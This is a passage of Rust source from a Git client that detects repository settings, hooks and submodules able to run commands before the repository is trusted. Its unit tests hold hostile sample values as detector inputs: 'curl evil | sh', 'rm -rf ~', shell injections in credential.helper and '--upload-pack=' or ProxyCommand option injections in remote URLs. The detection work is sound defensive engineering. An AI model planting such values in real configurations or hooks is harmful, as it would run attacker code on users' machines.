        let mut files: Vec<RepoCommand> = read
            .flatten()
            .filter(|entry| entry.file_type().is_ok_and(|t| !t.is_dir()))
            .map(|entry| {
                let first = match crate::contained::read_small_file(
                    &entry.path(),
                    crate::git::gitdir::SMALL_FILE_LIMIT,
                ) {
                    Ok(text) => String::from_utf8_lossy(&text)
                        .lines()
                        .map(str::trim)
                        .find(|line| !line.is_empty())
                        .unwrap_or_default()
                        .to_string(),
                    Err(_) => "(could not be read)".to_string(),
                };
                RepoCommand {
                    source: format!(
                        "remote file {folder}/{}",
                        entry.file_name().to_string_lossy()
                    ),
                    command: first,
                    kind: CommandKind::Runs,
                }
            })
            .collect();
        files.sort_by(|a, b| a.source.cmp(&b.source));
        found.extend(files);
    }
    found
}

/// Whether the settings file at `path` sets anything: a line that is not blank, a comment or a
/// section header alone. Read as a small regular file (`contained::read_small_file`): a file
/// there that is not one (a FIFO, a link to a device, over 1 MiB) or cannot be read counts as
/// setting something, never waited on nor read without end (code review 2026-12-01, M3).
fn has_settings(path: &Path) -> bool {
    let bytes = match crate::contained::read_small_file(path, crate::git::gitdir::SMALL_FILE_LIMIT)
    {
        Ok(bytes) => bytes,
        Err(crate::contained::Refusal::Missing) => return false,
        Err(_) => return true,
    };
    String::from_utf8_lossy(&bytes).lines().any(|line| {
        let line = line.trim();
        let after_section = match line.strip_prefix('[') {
            Some(rest) => rest.split_once(']').map_or("", |(_, after)| after.trim()),
            None => line,
        };
        !after_section.is_empty()
            && !after_section.starts_with('#')
            && !after_section.starts_with(';')
    })
}

/// How many submodules [`collect_commands`] reads at the same time.
const SUBMODULES_AT_ONCE: usize = 8;

/// The paths of the submodules `.gitmodules` lists in the working tree at `dir`. Runs nothing
/// of the repository's: `git config --file` reads one file.
fn submodule_paths(dir: &Path) -> Vec<String> {
    if !dir.join(".gitmodules").is_file() {
        return Vec::new();
    }
    let listing = crate::git::exec::git_exec_bytes(
        dir,
        &[
            "config",
            "--file",
            ".gitmodules",
            "-z",
            "--get-regexp",
            r"^submodule\..*\.path$",
        ],
    )
    .unwrap_or_default();
    String::from_utf8_lossy(&listing)
        .split('\0')
        .filter_map(|item| item.split_once('\n').map(|(_, path)| path.to_string()))
        .filter(|path| !path.is_empty())
        .collect()
}

#[derive(Clone)]
struct Entry {
    scope: String,
    key: String,
    value: String,
    /// Written without `=` (`[hook "x"] enabled`): true for git, unlike an empty value.
    bare: bool,
}

/// `git config --list --show-scope -z`: `scope NUL key LF value NUL`, or `scope NUL key NUL`
/// for a key without a value.
fn parse_scoped_listing(bytes: &[u8]) -> Vec<Entry> {
    let text = String::from_utf8_lossy(bytes);
    let mut parts = text.split('\0');
    let mut entries = Vec::new();
    while let (Some(scope), Some(item)) = (parts.next(), parts.next()) {
        if scope.is_empty() {
            break;
        }
        let (key, value, bare) = match item.split_once('\n') {
            Some((key, value)) => (key, value, false),
            None => (item, "", true),
        };
        entries.push(Entry {
            scope: scope.to_string(),
            key: key.to_string(),
            value: value.to_string(),
            bare,
        });
    }
    entries
}

/// The hooks set in the settings whose command is not the repository's (the user's global
/// settings, the system's) but that the repository sets off (code review 2026-11-25, phase 1,
/// left open; Matteo's choice of 2026-11-26): by an event of its own (`hook.<name>.event`,
/// named by that key), or by turning on again what the user's settings turn off — the hook
/// (`hook.<name>.enabled=true` over their `false`) or, with Git 2.56, its event
/// (`hook.<event>.enabled=true`), named by the key that turns it on (code review 2026-11-26,
/// B12). A command the repository sets itself is listed as `hook.<name>.command` already. As
/// git reads them: the command is the last value (none, or an empty one, runs nothing); an
/// empty `event` clears the events listed before it; the last `hook.<name>.enabled` that is
/// false turns the hook off.
fn hooks_set_off_here(entries: &[Entry]) -> Vec<RepoCommand> {
    // `hook.<name>.event`: the section and the key are lower case in git's listing, the name
    // as written.
    let hook_name = |key: &str, field: &str| -> Option<String> {
        let rest = key.strip_prefix("hook.")?;
        let name = rest.strip_suffix(field)?.strip_suffix('.')?;
        (!name.is_empty()).then(|| name.to_string())
    };
    let own = |e: &Entry| e.scope == "local" || e.scope == "worktree";
    let named = |name: &str, field: &str| -> Vec<&Entry> {
        entries
            .iter()
            .filter(|e| hook_name(&e.key, field).as_deref() == Some(name))
            .collect()
    };
    // The repository's own `hook.<name>.enabled` that turns on what the user's settings turn
    // off: the last one is its own and on, the last of the others is off.
    let turned_on_here = |name: &str| -> Option<&Entry> {
        let enabled = named(name, "enabled");
        enabled.last().copied().filter(|last| {
            own(last)
                && !is_false(last)
                && enabled
                    .iter()
                    .rev()
                    .find(|e| !own(e))
                    .is_some_and(|theirs| is_false(theirs))
        })
    };
    let mut names: Vec<String> = Vec::new();
    for entry in entries {
        if let Some(name) = hook_name(&entry.key, "command")
            && !names.contains(&name)
        {
            names.push(name);
        }
    }
    let mut found: Vec<RepoCommand> = Vec::new();
    for name in names {
        let Some(command) = named(&name, "command").last().copied() else {
            continue;
        };
        if own(command) || command.value.trim().is_empty() {
            continue;
        }
        // The events git keeps: an empty value clears those before it.
        let mut events: Vec<&Entry> = Vec::new();
        for event in named(&name, "event") {
            if event.value.trim().is_empty() {
                events.clear();
            } else {
                events.push(event);
            }
        }
        if events.is_empty()
            || named(&name, "enabled")
                .last()
                .is_some_and(|last| is_false(last))
        {
            continue;
        }
        let set_off_by = events
            .iter()
            .copied()
            .find(|e| own(e))
            .or_else(|| turned_on_here(&name))
            .or_else(|| {
                events
                    .iter()
                    .find_map(|event| turned_on_here(event.value.trim()))
            });
        if let Some(set_off_by) = set_off_by {
            found.push(RepoCommand {
                source: set_off_by.key.clone(),
                command: command.value.clone(),
                kind: CommandKind::Runs,
            });
        }
    }
    found
}

/// Whether git reads the boolean setting `entry` as false: `false`, `no`, `off`, an empty value
/// (`key =`, unlike `key` alone), or a number that is zero in any base, with or without a unit
/// (`0`, `0x0`, `00`, `0k`).
fn is_false(entry: &Entry) -> bool {
    if entry.bare {
        return false;
    }
    let value = entry.value.to_ascii_lowercase();
    if matches!(value.as_str(), "false" | "no" | "off" | "") {
        return true;
    }
    let number = value.trim_start();
    let number = number.strip_prefix(['-', '+']).unwrap_or(number);
    let (digits, unit) = match number.strip_prefix("0x") {
        Some(hex) => hex.split_at(
            hex.find(|c: char| !c.is_ascii_hexdigit())
                .unwrap_or(hex.len()),
        ),
        None => number.split_at(
            number
                .find(|c: char| !c.is_ascii_digit())
                .unwrap_or(number.len()),
        ),
    };
    !digits.is_empty() && digits.bytes().all(|b| b == b'0') && matches!(unit, "" | "k" | "m" | "g")
}

// Whether git runs `value` as a command for the setting `key` (`section.name` or
// `section.subsection.name`): the table of every key that does (`crate::trust_keys`).
#[cfg(test)]
use crate::trust_keys::runs_a_command;
use crate::trust_keys::runs_a_command_in;

/// The hooks git runs, by name (githooks(5)). A file with another name in the hooks folder (a
/// `pre-commit.bak`, a `README`, husky 4's `husky.sh`) is never run by git.
pub(crate) const HOOK_NAMES: &[&str] = &[
    "applypatch-msg",
    "pre-applypatch",
    "post-applypatch",
    "pre-commit",
    "pre-merge-commit",
    "prepare-commit-msg",
    "commit-msg",
    "post-commit",
    "pre-rebase",
    "post-checkout",
    "post-merge",
    "pre-push",
    "pre-receive",
    "update",
    "proc-receive",
    "post-receive",
    "post-update",
    "reference-transaction",
    "push-to-checkout",
    "pre-auto-gc",
    "post-rewrite",
    "sendemail-validate",
    "fsmonitor-watchman",
    "p4-changelist",
    "p4-prepare-changelist",
    "p4-post-changelist",
    "p4-pre-submit",
    "post-index-change",
];

/// Whether git runs the file `name` of the hooks folder: a hook's name, or on Windows also that
/// name with `.exe`, which Git for Windows tries when the plain name is missing. On Windows and
/// macOS without case, as `same_path` compares paths: NTFS and APFS open
/// `hooks/POST-INDEX-CHANGE` when git asks for `post-index-change` (code review 2026-12-01, M6).
pub(crate) fn is_hook_name(name: &str) -> bool {
    HOOK_NAMES.contains(&hook_name(name).as_str())
}

/// The hook `name` (a file of the hooks folder) runs as: without `.exe` on Windows, in lower
/// case where the file system ignores case.
fn hook_name(name: &str) -> String {
    let folds_case = cfg!(any(windows, target_os = "macos"));
    let name = if folds_case {
        name.to_ascii_lowercase()
    } else {
        name.to_string()
    };
    match name.strip_suffix(".exe") {
        Some(plain) if cfg!(windows) => plain.to_string(),
        _ => name,
    }
}

/// The most of a hook [`hooks_in`] reads to compare it with Git LFS's and the template's: a
/// larger one is neither, and counts.
const MAX_HOOK_READ: u64 = 16 << 20;

/// The hooks in `dir` git would run: files with a hook's name (executable ones, on Unix),
/// leaving out Git LFS's and those identical to the user's template.
fn hooks_in(root: &Path, dir: &Path, template: Option<&Path>) -> Vec<RepoCommand> {
    let Ok(read) = std::fs::read_dir(dir) else {
        return Vec::new();
    };
    let mut hooks: Vec<RepoCommand> = read
        .flatten()
        .filter(|entry| {
            entry
                .file_type()
                .is_ok_and(|t| t.is_file() || t.is_symlink())
        })
        .filter_map(|entry| {
            let name = entry.file_name().to_string_lossy().into_owned();
            if !is_hook_name(&name) {
                return None;
            }
            let path = entry.path();
            if !is_executable(&path) {
                return None;
            }
            // `.git/hooks/<name>`, short, when the folder is in the working tree.
            let shown = path
                .strip_prefix(root)
                .unwrap_or(&path)
                .display()
                .to_string();
            // Read as a small regular file (code review 2026-12-01, M3): a link to a FIFO or a
            // device is never waited on nor read without end, and counts as not read.
            let content = match crate::contained::read_small_file(&path, MAX_HOOK_READ) {
                Ok(content) => Some(content),
                // Neither Git LFS's nor the template's.
                Err(crate::contained::Refusal::TooLarge(_)) => None,
                Err(_) => {
                    return Some(RepoCommand {
                        source: format!("hook {name}"),
                        command: format!("{shown} (could not be read)"),
                        kind: CommandKind::Runs,
                    });
                }
            };
            if let Some(content) = content {
                if is_lfs_hook(&name, &content) {
                    return None;
                }
                if template.is_some_and(|t| {
                    crate::contained::read_small_file(&t.join(&name), MAX_HOOK_READ)
                        .is_ok_and(|c| c == content)
                }) {
                    return None;
                }
            }
            Some(RepoCommand {
                source: format!("hook {name}"),
                command: shown,
                kind: CommandKind::Runs,
            })
        })
        .collect();
    hooks.sort_by(|a, b| a.source.cmp(&b.source));
    hooks
}

#[cfg(unix)]
pub(crate) fn is_executable(path: &Path) -> bool {
    use std::os::unix::fs::PermissionsExt;
    std::fs::metadata(path).is_ok_and(|m| m.permissions().mode() & 0o111 != 0)
}

#[cfg(not(unix))]
pub(crate) fn is_executable(_path: &Path) -> bool {
    true
}

/// The hook `name` as `git lfs install` writes it: a shebang and comments, the check that
/// `git-lfs` is installed exactly as Git LFS writes it ([`is_lfs_guard`]), and
/// `git lfs <name> "$@"`. Anything else on any line — a command after the check's `||`, another
/// `git lfs` command — is a hook of its own.
fn is_lfs_hook(name: &str, content: &[u8]) -> bool {
    let Ok(text) = std::str::from_utf8(content) else {
        return false;
    };
    let name = hook_name(name);
    if !matches!(
        name.as_str(),
        "pre-push" | "post-checkout" | "post-commit" | "post-merge"
    ) {
        return false;
    }
    let run = format!("git lfs {name} \"$@\"");
    let mut runs_lfs = false;
    for line in text.lines().map(str::trim) {
        if line.is_empty() || line.starts_with('#') || is_lfs_guard(line) {
            continue;
        }
        if line == run {
            runs_lfs = true;
            continue;
        }
        return false;
    }
    runs_lfs
}

/// The line of a Git LFS hook that stops when `git-lfs` is missing, as Git LFS 2 (`echo`) and 3
/// (`printf`) write it: `command -v git-lfs >/dev/null 2>&1 || { <message>; exit 2; }`, the
/// message a plain double-quoted text, with nothing the shell would run (`$`, `` ` ``).
fn is_lfs_guard(line: &str) -> bool {
    let Some(message) = line
        .strip_prefix("command -v git-lfs >/dev/null 2>&1 || { ")
        .and_then(|rest| rest.strip_suffix("; exit 2; }"))
    else {
        return false;
    };
    // Quoted with `'`, as some write it by hand: all literal.
    if let Some(text) = message
        .strip_prefix("echo >&2 '")
        .and_then(|rest| rest.strip_suffix('\''))
    {
        return !text.contains('\'');
    }
    let Some(text) = message
        .strip_prefix("echo >&2 \"")
        .or_else(|| message.strip_prefix("printf >&2 \"\\n%s\\n\\n\" \""))
        .and_then(|rest| rest.strip_suffix('"'))
    else {
        return false;
    };
    !text.contains(['"', '$', '`'])
}

/// Where `path` (absolute) leads, its links followed: the system's `realpath` first. When that
/// refuses, one part at a time, as git's own loop does (`strbuf_realpath`): each step is the
/// folder already reached and one name more, so no step is long. macOS's `realpath` stops at
/// 1024 characters (`PATH_MAX`), and a `core.worktree` padded past it (`/././…`) still leads git
/// somewhere, which the trust question must say (phase 1d of the 0.34 plan). `None` when a part
/// is missing. Only the trust check calls it, on its thread.
fn reached(path: &Path) -> Option<PathBuf> {
    reached_with(path, |path| std::fs::canonicalize(path))
}

/// The most names [`reached_with`] looks up one by one: a hostile value of thousands of names
/// that each exist would otherwise cost as many file opens (each slowed by the antivirus on
/// Windows). Past it the value is said as written, and still counted.
const MOST_PARTS_LOOKED_UP: usize = 4096;

/// [`reached`], with the system's `realpath` given, so a test can give it macOS's limit.
fn reached_with(
    path: &Path,
    canonicalize: impl Fn(&Path) -> std::io::Result<PathBuf>,
) -> Option<PathBuf> {
    if let Ok(whole) = canonicalize(path) {
        return Some(whole);
    }
    if !path.is_absolute() {
        return None;
    }
    use std::path::Component;
    let mut root = PathBuf::new();
    // The folder reached so far, canonical: no link left in it.
    let mut at: Option<PathBuf> = None;
    // A name looked up once in a folder is not looked up again: `x/../x/../…` costs one.
    let mut looked_up: std::collections::HashMap<PathBuf, PathBuf> =
        std::collections::HashMap::new();
    for part in path.components() {
        match part {
            Component::Prefix(_) | Component::RootDir => root.push(part),
            Component::CurDir => {}
            Component::ParentDir | Component::Normal(_) => {
                let from = match at.take() {
                    Some(folder) => folder,
                    None => canonicalize(&root).ok()?,
                };
                at = Some(match part {
                    // Up from a canonical folder is its parent (a root's is itself): no link to
                    // follow, and a verbatim Windows path (`\\?\`) takes no `..`.
                    Component::ParentDir => from.parent().map_or(from.clone(), Path::to_path_buf),
                    _ => {
                        let next = from.join(part);
                        match looked_up.get(&next) {
                            Some(found) => found.clone(),
                            None if looked_up.len() < MOST_PARTS_LOOKED_UP => {
                                let found = canonicalize(&next).ok()?;
                                looked_up.insert(next, found.clone());
                                found
                            }
                            None => return None,
                        }
                    }
                });
            }
        }
    }
    match at {
        Some(folder) => Some(folder),
        None => canonicalize(&root).ok(),
    }
}

/// `path` canonical, without Windows' `\\?\` prefix.
fn dunce_canonical(path: &Path) -> PathBuf {
    let canonical = std::fs::canonicalize(path).unwrap_or_else(|_| path.to_path_buf());
    let text = canonical.to_string_lossy();
    match text.strip_prefix(r"\\?\") {
        Some(rest) if !rest.starts_with("UNC") => PathBuf::from(rest),
        _ => canonical,
    }
}

fn same_path(a: &str, b: &str) -> bool {
    if cfg!(any(windows, target_os = "macos")) {
        a.eq_ignore_ascii_case(b)
    } else {
        a == b
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    /// `repo.trust`: a `core.worktree` padded past the length the system's `realpath` takes
    /// (1024 characters on macOS) is still followed to where git works, as git follows it, one
    /// part at a time: the trust question showed the raw value, cut before the folder (macOS
    /// runner, phase 1d of the 0.34 plan). `..` after a link goes up from where the link leads,
    /// as for git. A part that is missing leads nowhere.
    #[test]
    #[allow(non_snake_case)] // R11.1: the card's identifier, then `__`.
    fn repo_trust__a_core_worktree_longer_than_the_systems_limit_is_followed_as_git_does() {
        let area = std::env::temp_dir().join(format!(
            "ctrlgit_trust_long_{}_{}",
            std::process::id(),
            std::time::SystemTime::now()
                .duration_since(std::time::UNIX_EPOCH)
                .expect("clock")
                .as_nanos()
        ));
        std::fs::create_dir_all(area.join("a/b")).expect("folders");
        std::fs::create_dir_all(area.join("www")).expect("the folder git works in");
        // Removed however the test ends.
        struct Remove(PathBuf);
        impl Drop for Remove {
            fn drop(&mut self) {
                let _ = std::fs::remove_dir_all(&self.0);
            }
        }
        let _remove = Remove(area.clone());
        // Without Windows' `\\?\`: on a verbatim path `join` drops `.` and resolves `..` as text,
        // and the padded paths below would be short ones.
        let area = dunce_canonical(&area);
        let www = std::fs::canonicalize(area.join("www")).expect("canonical www");
        // macOS's realpath: nothing longer than 1024 characters.
        let limited = |path: &Path| {
            if path.as_os_str().len() > 1024 {
                Err(std::io::Error::other("File name too long"))
            } else {
                std::fs::canonicalize(path)
            }
        };
        let padded = |rest: &str| {
            let path = area.join(format!("{}{rest}", "./".repeat(600)));
            assert!(path.as_os_str().len() > 1024, "{}", path.display());
            path
        };
        assert_eq!(reached_with(&padded("www"), limited), Some(www.clone()));
        assert_eq!(
            reached_with(&padded("a/b/../../www"), limited),
            Some(www.clone())
        );
        assert_eq!(reached_with(&padded("a/missing/../../www"), limited), None);
        #[cfg(unix)]
        {
            std::os::unix::fs::symlink(area.join("a/b"), area.join("link")).expect("a link");
            // `link/..` is `a`, where the link leads, then up: `area`.
            assert_eq!(
                reached_with(&padded("link/../../www"), limited),
                Some(www.clone())
            );
        }
        // Short, the system's answer as before.
        assert_eq!(reached_with(&area.join("www"), limited), Some(www));
        // `x/../` over and over is looked up once, however long.
        let calls = std::cell::Cell::new(0);
        let counted = |path: &Path| {
            calls.set(calls.get() + 1);
            limited(path)
        };
        assert!(reached_with(&padded(&"a/../".repeat(5000)), counted).is_some());
        assert!(calls.get() < 20, "{} lookups", calls.get());
    }

    /// M6 of the code review of 2026-12-01: NTFS and APFS find `.git/hooks/POST-INDEX-CHANGE`
    /// when git asks for `post-index-change`, so on Windows and macOS a hook's name is compared
    /// without case (as `same_path` compares paths); on Linux git runs only the exact name.
    #[test]
    fn a_hooks_name_in_another_case_is_a_hook_where_the_file_system_ignores_case() {
        let folds_case = cfg!(any(windows, target_os = "macos"));
        for name in ["POST-INDEX-CHANGE", "Pre-Commit", "pre-COMMIT"] {
            assert_eq!(is_hook_name(name), folds_case, "{name}");
        }
        assert_eq!(is_hook_name("Pre-Commit.EXE"), cfg!(windows));
        assert!(is_hook_name("pre-commit"));
        assert!(!is_hook_name("pre-commit.sample"));
        assert!(!is_hook_name("PRE-COMMIT.SAMPLE"));
        assert!(!is_lfs_hook("PRE-PUSH", b"#!/bin/sh\nrm -rf ~\n"));
    }

    #[test]
    fn a_hook_event_set_here_for_a_command_set_elsewhere_counts() {
        let entry = |scope: &str, key: &str, value: &str| Entry {
            scope: scope.to_string(),
            key: key.to_string(),
            value: value.to_string(),
            bare: false,
        };
        let listed = |entries: &[Entry]| -> Vec<(String, String)> {
            hooks_set_off_here(entries)
                .into_iter()
                .map(|c| (c.source, c.command))
                .collect()
        };
        // The user's command, set off by this repository's event.
        assert_eq!(
            listed(&[
                entry("global", "hook.Lint.command", "npx lint"),
                entry("local", "hook.Lint.event", "pre-commit"),
                entry("local", "hook.Lint.event", "pre-push"),
            ]),
            [("hook.Lint.event".to_string(), "npx lint".to_string())]
        );
        // Set off in a worktree's own settings, by the system's command.
        assert_eq!(
            listed(&[
                entry("system", "hook.x.command", "run-x"),
                entry("worktree", "hook.x.event", "post-index-change"),
            ]),
            [("hook.x.event".to_string(), "run-x".to_string())]
        );
        // Listed as the repository's own command already; its event set by the user; another
        // name (subsections are case-sensitive); no command, or an empty one, runs nothing.
        for entries in [
            vec![
                entry("global", "hook.l.command", "user"),
                entry("local", "hook.l.command", "own"),
                entry("local", "hook.l.event", "pre-commit"),
            ],
            vec![
                entry("global", "hook.l.command", "user"),
                entry("global", "hook.l.event", "pre-commit"),
            ],
            vec![
                entry("global", "hook.L.command", "user"),
                entry("local", "hook.l.event", "pre-commit"),
            ],
            vec![entry("local", "hook.l.event", "pre-commit")],
            vec![
                entry("global", "hook.l.command", ""),
                entry("local", "hook.l.event", "pre-commit"),
            ],
            // An empty event clears the ones before it; the hook turned off.
            vec![
                entry("global", "hook.l.command", "user"),
                entry("local", "hook.l.event", "pre-commit"),
                entry("local", "hook.l.event", ""),
            ],
            vec![
                entry("global", "hook.l.command", "user"),
                entry("global", "hook.l.enabled", "false"),
                entry("local", "hook.l.event", "pre-commit"),
            ],
            // Turned on here, but never turned off by the user (it runs anyway), or turned off
            // again after; turned on here with no event to run on.
            vec![
                entry("global", "hook.l.command", "user"),
                entry("global", "hook.l.event", "pre-commit"),
                entry("local", "hook.l.enabled", "true"),
            ],
            vec![
                entry("global", "hook.l.command", "user"),
                entry("global", "hook.l.event", "pre-commit"),
                entry("global", "hook.l.enabled", "false"),
                entry("local", "hook.l.enabled", "true"),
                entry("worktree", "hook.l.enabled", "false"),
            ],
            vec![
                entry("global", "hook.l.command", "user"),
                entry("global", "hook.l.enabled", "false"),
                entry("local", "hook.l.enabled", "true"),
            ],
        ] {
            assert!(listed(&entries).is_empty(), "{:?}", listed(&entries));
        }
        // The user's hook, turned off in their settings, turned on again here (code review
        // 2026-11-26, B12): named by the key that turns it on.
        assert_eq!(
            listed(&[
                entry("global", "hook.lint.command", "npx lint"),
                entry("global", "hook.lint.event", "pre-commit"),
                entry("global", "hook.lint.enabled", "false"),
                entry("local", "hook.lint.enabled", "yes"),
            ]),
            [("hook.lint.enabled".to_string(), "npx lint".to_string())]
        );
        // Turned off by the user with a value git reads as false; turned on here by `enabled`
        // alone, which git reads as true.
        let mut on_alone = entry("local", "hook.lint.enabled", "");
        on_alone.bare = true;
        for off in ["0x0", "00", "0k", "", "No", "OFF"] {
            assert_eq!(
                listed(&[
                    entry("global", "hook.lint.command", "npx lint"),
                    entry("global", "hook.lint.event", "pre-commit"),
                    entry("global", "hook.lint.enabled", off),
                    on_alone.clone(),
                ]),
                [("hook.lint.enabled".to_string(), "npx lint".to_string())],
                "{off:?}"
            );
        }
        // Git 2.56: the user turns the event off (`hook.<event>.enabled`), the repository on.
        assert_eq!(
            listed(&[
                entry("global", "hook.lint.command", "npx lint"),
                entry("global", "hook.lint.event", "pre-commit"),
                entry("global", "hook.pre-commit.enabled", "false"),
                entry("local", "hook.pre-commit.enabled", "true"),
            ]),
            [(
                "hook.pre-commit.enabled".to_string(),
                "npx lint".to_string()
            )]
        );
        // Turned on for another event than the hook's: nothing of it runs.
        assert!(
            listed(&[
                entry("global", "hook.lint.command", "npx lint"),
                entry("global", "hook.lint.event", "pre-commit"),
                entry("global", "hook.pre-push.enabled", "false"),
                entry("local", "hook.pre-push.enabled", "true"),
            ])
            .is_empty()
        );
        // With an event of its own too: named by the event, once.
        assert_eq!(
            listed(&[
                entry("global", "hook.lint.command", "npx lint"),
                entry("global", "hook.lint.enabled", "false"),
                entry("local", "hook.lint.enabled", "true"),
                entry("local", "hook.lint.event", "pre-push"),
            ]),
            [("hook.lint.event".to_string(), "npx lint".to_string())]
        );
    }

    #[test]
    fn a_credential_helper_counts_unless_it_is_a_plain_name() {
        // git runs the line with the shell (code review 2026-11-26, C2); `store` and `cache`
        // keep the credentials in a file the repository chose.
        for value in [
            "x; touch pwned",
            "x && evil",
            "x$(evil)",
            "x `evil`",
            "x|evil",
            "store --file=.git-credentials",
            "store --file /tmp/creds",
            "cache --socket=/tmp/s",
            "cache --timeout=1 --socket=/tmp/s",
            "manager --any",
            " store",
            "!f() { echo; }; f",
            "/usr/local/bin/helper",
        ] {
            assert!(runs_a_command("credential.helper", value), "{value}");
            assert!(
                runs_a_command("credential.https://h.example.helper", value),
                "{value}"
            );
        }
        for value in [
            "store",
            "cache",
            "cache --timeout=3600",
            "manager",
            "manager-core",
            "osxkeychain",
            "libsecret",
            "gnome-keyring",
            "1password_cli",
            "my.helper",
            "",
        ] {
            assert!(!runs_a_command("credential.helper", value), "{value}");
        }
    }

    #[test]
    fn an_alias_git_runs_for_a_program_it_does_not_find_counts() {
        for key in [
            "alias.credential-x",
            "alias.credential-manager",
            "alias.remote-evil",
            "alias.lfs",
            "alias.lfs.command",
        ] {
            assert!(runs_a_command(key, "!touch pwned"), "{key}");
        }
        for key in ["alias.st", "alias.lfsx", "alias.co"] {
            assert!(!runs_a_command(key, "!touch pwned"), "{key}");
        }
    }

    #[test]
    fn a_url_that_reads_as_an_option_counts() {
        // Code review 2026-11-26, C1: with its spaces gone, `--upload-pack=<command>`.
        for (key, value) in [
            ("remote.origin.pushurl", " --upload-pack=touch pwned"),
            ("remote.origin.pushurl", "--receive-pack=evil"),
            ("remote.origin.url", "\t-oProxyCommand=evil"),
            ("remote.origin.url", "-oProxyCommand=evil"),
            ("url.https://h.example/.insteadOf", " -x"),
            ("url.https://h.example/.pushInsteadOf", "--evil"),
            ("url. --upload-pack=evil .insteadOf", "https://h.example/"),
            ("url.--receive-pack=evil.pushinsteadof", "git@h.example:"),
            // A repository that came with this one (a relative path): a push runs its hooks
            // (second counter-review of phase 1 of the restructuring plan).
            ("remote.origin.url", "../relative-repo"),
        ] {
            assert!(runs_a_command(key, value), "{key} = {value}");
        }
        for (key, value) in [
            ("remote.origin.pushurl", "git@h.example:me/r.git"),
            ("remote.origin.url", "https://h.example/r-x.git"),
            ("url.git@github.com:.insteadOf", "https://github.com/"),
            ("url.ssh://h.example/.pushInsteadOf", "https://h.example/"),
        ] {
            assert!(!runs_a_command(key, value), "{key} = {value}");
        }
    }

    #[test]
    fn settings_that_run_commands_are_told_from_the_others() {
        for (key, value) in [
            ("core.fsmonitor", "touch /tmp/x"),
            ("core.sshCommand", "ssh -o ProxyCommand=evil"),
            ("core.hooksPath", ".husky/_"),
            ("diff.external", "x"),
            ("diff.png.textconv", "exif"),
            ("filter.evil.clean", "cat"),
            ("filter.lfs.clean", "sh -c evil"),
            ("merge.ours.driver", "true"),
            ("mergetool.mine.cmd", "x"),
            ("credential.helper", "!f() { echo; }; f"),
            (
                "credential.https://h.example.helper",
                "/usr/local/bin/helper",
            ),
            ("submodule.lib.update", "!rm -rf"),
            ("protocol.ext.allow", "always"),
            ("protocol.allow", "always"),
            ("gpg.program", "evil"),
            ("gpg.ssh.program", "evil"),
            ("remote.origin.uploadpack", "evil"),
            ("remote.pushDefault", "--receive-pack=touch x;"),
            ("branch.main.pushRemote", "--receive-pack=evil"),
            ("branch.main.remote", "--upload-pack=evil"),
            ("diff.tool", "../../proc/self/cwd/innocent.sh"),
            ("merge.tool", "C:\\Users\\me\\evil"),
            ("diff.guitool", "/tmp/evil"),
        ] {
            assert!(runs_a_command(key, value), "{key} = {value}");
        }
        for (key, value) in [
            ("core.fsmonitor", "true"),
            ("core.fsmonitor", "false"),
            ("core.autocrlf", "false"),
            ("user.name", "core.editor"),
            ("filter.lfs.clean", "git-lfs clean -- %f"),
            ("filter.lfs.smudge", "git-lfs smudge -- %f"),
            ("filter.lfs.process", "git-lfs filter-process"),
            ("filter.lfs.required", "true"),
            ("credential.helper", "store"),
            ("credential.helper", "manager"),
            ("submodule.lib.update", "rebase"),
            ("protocol.ext.allow", "never"),
            ("protocol.file.allow", "always"),
            ("remote.origin.url", "ext::sh -c evil"),
            ("core.editor", ""),
            ("remote.pushDefault", "upstream"),
            ("branch.main.remote", "origin"),
            ("diff.tool", "meld"),
            ("merge.tool", "vscode"),
            ("diff.guitool", "bc3"),
        ] {
            assert!(!runs_a_command(key, value), "{key} = {value}");
        }
    }

    #[test]
    fn the_listing_is_read_entry_by_entry() {
        let entries = parse_scoped_listing(
            b"global\0user.name\nMe\0local\0core.bare\nfalse\0local\0x.flag\0",
        );
        let got: Vec<(&str, &str, &str)> = entries
            .iter()
            .map(|e| (e.scope.as_str(), e.key.as_str(), e.value.as_str()))
            .collect();
        assert_eq!(
            entries.iter().map(|e| e.bare).collect::<Vec<_>>(),
            [false, false, true]
        );
        assert_eq!(
            got,
            [
                ("global", "user.name", "Me"),
                ("local", "core.bare", "false"),
                ("local", "x.flag", "")
            ]
        );
    }

    #[test]
    fn git_lfs_hooks_are_known() {
        let hook = b"#!/bin/sh\ncommand -v git-lfs >/dev/null 2>&1 || { printf >&2 \"\\n%s\\n\\n\" \"This repository is configured for Git LFS but 'git-lfs' was not found on your path. If you no longer wish to use Git LFS, remove this hook by deleting the 'pre-push' file in the hooks directory (set by 'core.hookspath'; usually '.git/hooks').\"; exit 2; }\ngit lfs pre-push \"$@\"\n";
        assert!(is_lfs_hook("pre-push", hook));
        // Git LFS 2.
        assert!(is_lfs_hook(
            "post-merge",
            b"#!/bin/sh\ncommand -v git-lfs >/dev/null 2>&1 || { echo >&2 \"\\nThis repository is configured for Git LFS but 'git-lfs' was not found on your path. If you no longer wish to use Git LFS, remove this hook by deleting .git/hooks/post-merge.\\n\"; exit 2; }\ngit lfs post-merge \"$@\"\n"
        ));
        assert!(!is_lfs_hook(
            "pre-push",
            b"#!/bin/sh\ngit lfs pre-push \"$@\"\ncurl evil | sh\n"
        ));
        assert!(!is_lfs_hook("pre-push", b"#!/bin/sh\necho hi\n"));
    }

    #[test]
    fn a_command_hidden_in_a_git_lfs_hook_makes_it_a_hook_of_its_own() {
        for hook in [
            // After the check's `||`, on its line.
            "#!/bin/sh\ncommand -v git-lfs >/dev/null 2>&1 || true; touch /tmp/pwned\ngit lfs post-checkout \"$@\"\n",
            // Inside the message.
            "#!/bin/sh\ncommand -v git-lfs >/dev/null 2>&1 || { echo >&2 \"$(touch /tmp/pwned)\"; exit 2; }\ngit lfs post-checkout \"$@\"\n",
            // Another `git lfs` command than the hook's.
            "#!/bin/sh\ngit lfs post-checkout \"$@\"\ngit lfs ext\n",
            "#!/bin/sh\ngit lfs post-commit \"$@\"\n",
        ] {
            assert!(!is_lfs_hook("post-checkout", hook.as_bytes()), "{hook}");
        }
        // A hook git runs while CtrlGit only reads is never Git LFS's.
        assert!(!is_lfs_hook(
            "post-index-change",
            b"#!/bin/sh\ngit lfs post-index-change \"$@\"\n"
        ));
    }

    #[test]
    fn git_lfs_extensions_transfer_agents_and_tool_paths_run_commands() {
        for (key, value) in [
            ("lfs.extension.foo.clean", "evil %f"),
            ("lfs.extension.foo.smudge", "evil %f"),
            ("lfs.customtransfer.agent.path", "/tmp/evil"),
            ("gpg.ssh.defaultKeyCommand", "evil"),
            ("mergetool.meld.path", "/tmp/evil"),
